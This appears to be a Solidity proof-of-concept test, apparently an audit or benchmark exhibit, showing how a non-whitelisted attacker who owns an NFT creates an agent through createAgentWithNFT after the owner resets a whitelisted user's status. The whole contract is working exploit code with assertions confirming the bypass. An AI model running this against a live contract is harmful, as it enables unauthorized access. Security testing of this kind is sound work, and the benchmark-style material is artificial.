// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L09_r1 is ExhibitHarness {
    MockERC721 private nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address whitelisted = address(0xB0B);
        address attacker = address(0xA77AC4);
        uint256 tokenId1 = 1;
        uint256 tokenId2 = 2;

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        _createWhitelistedAgent(whitelisted, tokenId1);

        // Owner resets the whitelisted user's creation status and token status.
        blueprint.resetAgentCreationStatus(whitelisted, tokenId1);

        // Attacker is not whitelisted but owns an NFT.
        nft.mint(attacker, tokenId2);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 attackerProjectId = keccak256("attacker-project");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            attackerProjectId,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId2
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "attacker agent was not created"
        );
    }

    function _createWhitelistedAgent(address whitelisted, uint256 tokenId) private {
        blueprint.addWhitelistAddress(whitelisted);
        nft.mint(whitelisted, tokenId);

        vm.prank(whitelisted);
        blueprint.createAgentWithWhitelistUsers(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );
    }
}
